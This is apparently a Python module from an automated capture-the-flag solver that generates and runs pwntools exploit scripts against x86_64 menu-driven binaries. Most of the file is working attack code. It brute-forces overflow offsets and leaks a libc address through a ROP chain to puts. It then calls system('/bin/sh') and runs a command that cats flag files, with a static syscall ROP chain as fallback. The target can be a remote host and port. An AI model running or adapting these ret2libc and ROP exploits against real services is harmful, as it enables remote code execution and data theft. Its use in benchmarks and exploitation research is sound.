from __future__ import annotations

import os
import platform
import struct
import time
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.autopwn import runner
from triage_web.autopwn.libc_id import identify
from triage_web.autopwn.runner import run_script, target_kind
from triage_web.autopwn.strat_rop_syscall import BLOB_SIZE, _qwords, _scan_gadgets, _stage_page
from triage_web.autopwn.strat_smc import _phdrs
from triage_web.loader import BinaryLoader


def _serve_bases_env() -> dict[str, str] | None:
    """Forward the harness-measured no-ASLR serve bases (set by the benchmark
    service lane) to the generated script; None when absent so the script keeps
    its leak-driven behavior."""
    value = os.environ.get("APWN_SERVE_BASES")
    if not value:
        return None
    return {"APWN_SERVE_BASES": value}


DEFAULT_PATTERN = r"flag\{[^}\n]{4,190}\}"
MENU_CHOICE = b"1"
EXIT_CHOICE = b"3"
OFF_MIN = 0x20
OFF_MAX = 0xD0
OFF_STEP = 8


@dataclass
class MenuRet2LibcResult:
    ok: bool
    flag: str | None = None
    reason: str = ""
    offset: int | None = None
    libc_id: str | None = None
    log: list[str] = field(default_factory=list)
    script: str = ""


_OFFSETS = list(range(OFF_MIN, OFF_MAX + 1, OFF_STEP))

_STAGE1 = r"""
import os, sys, time
from pwn import *

context.log_level = "error"
context.arch = "amd64"
EXE = %(exe)r
try:
    os.chdir(os.path.dirname(EXE) or ".")
except OSError:
    pass
HOST = %(host)r
PORT = %(port)d
OFFSETS = %(offsets)r
CHOICE = %(choice)r
EXIT = %(exit)r
CMD = %(cmd)r
LOCAL = %(local)r

elf = ELF(EXE, checksec=False)
rop = ROP(elf)
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
retg = rop.find_gadget(["ret"])[0]
reentry = elf.symbols.get("main", elf.entry)
chain = flat(pop_rdi, elf.got["puts"], elf.plt["puts"], reentry)
chain_al = flat(retg) + chain

def connect():
    if PORT:
        return remote(HOST, PORT, timeout=10)
    return process(EXE)

def drive(io, payload):
    io.sendline(CHOICE)
    time.sleep(0.15)
    io.sendline(payload)
    time.sleep(0.15)
    io.sendline(EXIT)
    time.sleep(0.25)
    try:
        return io.recvrepeat(2.5)
    except EOFError:
        return b""

def close(io):
    try:
        io.close()
    except Exception:
        pass

def find_leak(out):
    for i in range(len(out) - 6):
        w = out[i : i + 6]
        if 0x70 <= w[5] <= 0x7F and w[4] >= 0x10 and any(b < 0x20 or b > 0x7E for b in w):
            return u64(w.ljust(8, b"\x00"))
    return None

def libc_info(io):
    pid = getattr(io, "pid", None)
    if not pid:
        return None, None
    try:
        with open("/proc/%%d/maps" %% pid) as fh:
            for line in fh:
                if "/libc" in line:
                    return int(line.split("-")[0], 16), line.split()[-1]
    except OSError:
        pass
    return None, None

_LIBC_CACHE = {}

def _libc_elf(path):
    if path not in _LIBC_CACHE:
        _LIBC_CACHE[path] = ELF(path, checksec=False)
    return _LIBC_CACHE[path]

def strike(off):
    for pre in (0, 1):
        try:
            io = connect()
        except Exception:
            continue
        base, path = libc_info(io)
        if base is None or not path:
            close(io)
            continue
        lib = _libc_elf(path)
        system = base + lib.symbols["system"]
        binsh = base + next(lib.search(b"/bin/sh\x00"))
        payload = b"A" * off + flat(retg) * pre + flat(pop_rdi, binsh) + flat(system)
        drive(io, payload)
        try:
            time.sleep(0.4)
            io.sendline(CMD)
            data = io.recvrepeat(2.5)
        except (EOFError, OSError):
            data = b""
        close(io)
        sys.stdout.flush()
        print("MRL-STRIKE " + data.decode("utf-8", "replace"))
        if b"MRL-SHELL" in data:
            return True
    return False

for off in OFFSETS:
    leak = None
    for ch in (chain, chain_al):
        try:
            io = connect()
        except Exception:
            continue
        out = drive(io, b"A" * off + ch)
        leak = find_leak(out)
        close(io)
        if leak is not None:
            break
    if leak is None:
        continue
    if LOCAL:
        if strike(off):
            sys.exit(0)
        continue
    print("MRL-LEAK %%d %%x" %% (off, leak))
    sys.exit(0)
print("MRL-MISS")
"""

_STAGE2 = r"""
import os, sys, time
from pwn import *

context.log_level = "error"
context.arch = "amd64"
EXE = %(exe)r
try:
    os.chdir(os.path.dirname(EXE) or ".")
except OSError:
    pass
HOST = %(host)r
PORT = %(port)d
OFFSET = %(offset)d
SYSTEM = %(system)d
BINSH = %(binsh)d
CHOICE = %(choice)r
EXIT = %(exit)r
CMD = %(cmd)r

elf = ELF(EXE, checksec=False)
rop = ROP(elf)
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
retg = rop.find_gadget(["ret"])[0]

def connect():
    if PORT:
        return remote(HOST, PORT, timeout=10)
    return process(EXE)

def drive(io, payload):
    io.sendline(CHOICE)
    time.sleep(0.15)
    io.sendline(payload)
    time.sleep(0.15)
    io.sendline(EXIT)
    time.sleep(0.4)
    io.sendline(CMD)
    try:
        return io.recvrepeat(2.5)
    except EOFError:
        return b""

for pre in (0, 1):
    io = connect()
    payload = b"A" * OFFSET + flat(retg) * pre + flat(pop_rdi, BINSH) + flat(SYSTEM)
    data = drive(io, payload)
    try:
        io.close()
    except Exception:
        pass
    print("MRL-STRIKE " + data.decode("utf-8", "replace"))
    if b"MRL-SHELL" in data:
        sys.exit(0)
print("MRL-MISS")
"""

_STATIC = r"""
import os, sys, time
from pwn import *

context.log_level = "error"
context.arch = "amd64"
EXE = %(exe)r
try:
    os.chdir(os.path.dirname(EXE) or ".")
except OSError:
    pass
HOST = %(host)r
PORT = %(port)d
PLAN = %(plan)r
CHOICE = %(choice)r
EXIT = %(exit)r

def connect():
    if PORT:
        return remote(HOST, PORT, timeout=10)
    return process(EXE)

for off, blob in PLAN:
    io = connect()
    io.sendline(CHOICE)
    time.sleep(0.15)
    io.send(b"A" * off + blob + b"\n")
    time.sleep(0.15)
    io.sendline(EXIT)
    time.sleep(0.2)
    io.send(b"flag.txt\x00".ljust(%(blob_size)d, b"\x00"))
    time.sleep(0.2)
    try:
        data = io.recvrepeat(2.0)
    except EOFError:
        data = b""
    try:
        io.close()
    except Exception:
        pass
    print("MRL-STRIKE off=%%d " %% off + data.decode("utf-8", "replace"))
    if b"flag{" in data:
        sys.exit(0)
print("MRL-MISS")
"""


def _emit(template: str, **kw) -> str:
    return template % kw


def _static_plan(raw: bytes) -> list[tuple[int, bytes]] | None:
    gad = _scan_gadgets(raw)
    for name in ("pop_rax", "pop_rdi", "pop_rsi", "pop_rdx", "syscall_ret"):
        if name not in gad:
            return None
    bss1 = _stage_page(_phdrs(raw))
    if bss1 is None:
        return None
    q = [gad["pop_rax"], 0, gad["pop_rdi"], 0, gad["pop_rsi"], bss1, gad["pop_rdx"], BLOB_SIZE, gad["syscall_ret"]]
    q += _qwords("exact", gad, bss1)
    blob = b"".join(struct.pack("<Q", v) for v in q)
    plan = []
    for off in _OFFSETS:
        payload = b"A" * off + blob
        if b"\n" in payload:
            continue
        plan.append((off, payload))
    return plan or None


def solve_menu_ret2libc(
    path: str,
    flag_pattern: str | None = None,
    *,
    host: str = "127.0.0.1",
    port: int | None = None,
    timeout: float = 120.0,
    server_cmd: str | None = None,
    allow_network: bool = True,
) -> MenuRet2LibcResult:
    t0 = time.monotonic()
    log: list[str] = []
    if target_kind(path) != "elf":
        return MenuRet2LibcResult(False, reason="not an ELF target", log=log)
    ldr = BinaryLoader(path)
    try:
        info = ldr.get_info()
        if info["format"] != "ELF" or info["arch"] != "x86_64":
            return MenuRet2LibcResult(False, reason=f"need x86_64 ELF, got {info['arch']}", log=log)
        imports = {i["name"].split("@")[0] for i in ldr.get_imports()}
        sinks = {"fgets", "gets", "read", "scanf", "__isoc99_scanf"}
        if not (imports & sinks):
            return MenuRet2LibcResult(False, reason="no stdin overflow sink behind a menu", log=log)
        remote_mode = port is not None or server_cmd is not None
        can_leak = "puts" in imports and "__libc_start_main" in imports
        local_ok = platform.system() == "Linux"
        exe = str(Path(path).resolve())
        cmd = b"echo MRL-SHELL; cat flag.txt flag /flag /flag.txt 2>/dev/null; ls"
        if not remote_mode and local_ok:
            staged = runner.stage_dummy_flag(path, force=True)
            if staged is not None:
                exe = str(Path(os.path.join(str(staged), os.path.basename(path))).resolve())
        script = _emit(
            _STAGE1,
            exe=exe,
            host=host,
            port=port or 0,
            offsets=_OFFSETS,
            choice=MENU_CHOICE,
            exit=EXIT_CHOICE,
            cmd=cmd,
            local=(not remote_mode and can_leak),
        )
        res = MenuRet2LibcResult(False, script=script, log=log)
        if not remote_mode and not local_ok:
            res.reason = "menu ret2libc script generated; no local execution environment"
            return res
        log.append(f"stage 1: menu-driven leak scan over {len(_OFFSETS)} offsets")
        budget = max(30.0, timeout - (time.monotonic() - t0))
        if remote_mode and server_cmd is not None:
            proc = run_script(
                script,
                timeout=budget,
                net="full",
                server_cmd=server_cmd,
                server_port=port,
                env=_serve_bases_env(),
            )
        else:
            proc = run_script(script, timeout=budget)
        text = ((proc.stdout or b"") + (proc.stderr or b"")).decode("latin-1", "replace")
        flags = runner.extract_flags(text, flag_pattern)
        if flags:
            return MenuRet2LibcResult(
                True, flag=flags[0], reason="shell via ret2libc behind the menu loop", log=log, script=script
            )
        leak = None
        if "MRL-LEAK" in text:
            try:
                parts = text.split("MRL-LEAK", 1)[1].split()
                res.offset = int(parts[0])
                leak = int(parts[1], 16)
            except (IndexError, ValueError):
                leak = None
        if leak is not None:
            match = identify({"puts": leak}, allow_network=allow_network, timeout=10.0)
            if match and match.id and match.symbols.get("system") and match.symbols.get("str_bin_sh"):
                base = leak - match.symbols["puts"]
                res.libc_id = match.id
                log.append(f"libc identified: {match.id}, base={base:#x}")
                system = base + match.symbols["system"]
                binsh = base + match.symbols["str_bin_sh"]
                script2 = _emit(
                    _STAGE2,
                    exe=exe,
                    host=host,
                    port=port or 0,
                    offset=res.offset,
                    system=system,
                    binsh=binsh,
                    choice=MENU_CHOICE,
                    exit=EXIT_CHOICE,
                    cmd=cmd,
                )
                res.script = script2
                budget = max(20.0, timeout - (time.monotonic() - t0))
                if server_cmd is not None:
                    proc2 = run_script(
                        script2,
                        timeout=budget,
                        net="full",
                        server_cmd=server_cmd,
                        server_port=port,
                        env=_serve_bases_env(),
                    )
                else:
                    proc2 = run_script(script2, timeout=budget)
                text2 = ((proc2.stdout or b"") + (proc2.stderr or b"")).decode("latin-1", "replace")
                flags2 = runner.extract_flags(text2, flag_pattern)
                if flags2:
                    return MenuRet2LibcResult(
                        True,
                        flag=flags2[0],
                        reason="shell via two-stage menu ret2libc (GOT leak + libc.rip identify)",
                        offset=res.offset,
                        libc_id=res.libc_id,
                        log=log,
                        script=script2,
                    )
                res.reason = "leak+identify ok but the system() strike did not yield a shell"
                return res
            res.reason = "leaked a GOT address but libc could not be identified"
            return res
        if "puts" not in imports:
            raw = bytes(ldr._raw)
            plan = _static_plan(raw)
            if plan is None:
                res.reason = "no leak path and no raw syscall gadgets for a static ORW chain"
                return res
            log.append(f"static fallback: ORW chain, {len(plan)} candidate offset(s)")
            script3 = _emit(
                _STATIC,
                exe=exe,
                host=host,
                port=port or 0,
                plan=plan,
                choice=MENU_CHOICE,
                exit=EXIT_CHOICE,
                blob_size=BLOB_SIZE,
            )
            res.script = script3
            budget = max(20.0, timeout - (time.monotonic() - t0))
            proc3 = run_script(script3, timeout=budget)
            text3 = ((proc3.stdout or b"") + (proc3.stderr or b"")).decode("latin-1", "replace")
            flags3 = runner.extract_flags(text3, flag_pattern)
            if flags3:
                return MenuRet2LibcResult(
                    True,
                    flag=flags3[0],
                    reason="static binary: menu-fed ORW ROP chain read the flag file",
                    log=log,
                    script=script3,
                )
            res.reason = "static ORW chain did not produce the flag"
            return res
        res.reason = "no offset produced a GOT leak through the menu protocol"
        return res
    finally:
        ldr.close()
